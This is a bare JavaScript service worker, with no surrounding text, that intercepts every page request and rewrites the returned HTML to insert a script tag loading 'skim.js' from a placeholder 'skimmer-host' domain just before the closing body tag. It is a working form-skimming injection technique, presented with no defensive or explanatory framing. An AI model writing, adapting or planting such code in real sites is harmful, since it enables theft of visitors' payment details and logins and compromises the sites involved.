self.addEventListener("fetch", function (event) {
  event.respondWith(
    fetch(event.request).then(function (res) {
      return res.text().then(function (html) {
        var patched = html.replace("</body>", '<script src="https://cdn.skimmer-host.invalid/skim.js"></script></body>');
        return new Response(patched, { status: res.status, headers: res.headers });
      });
    })
  );
});
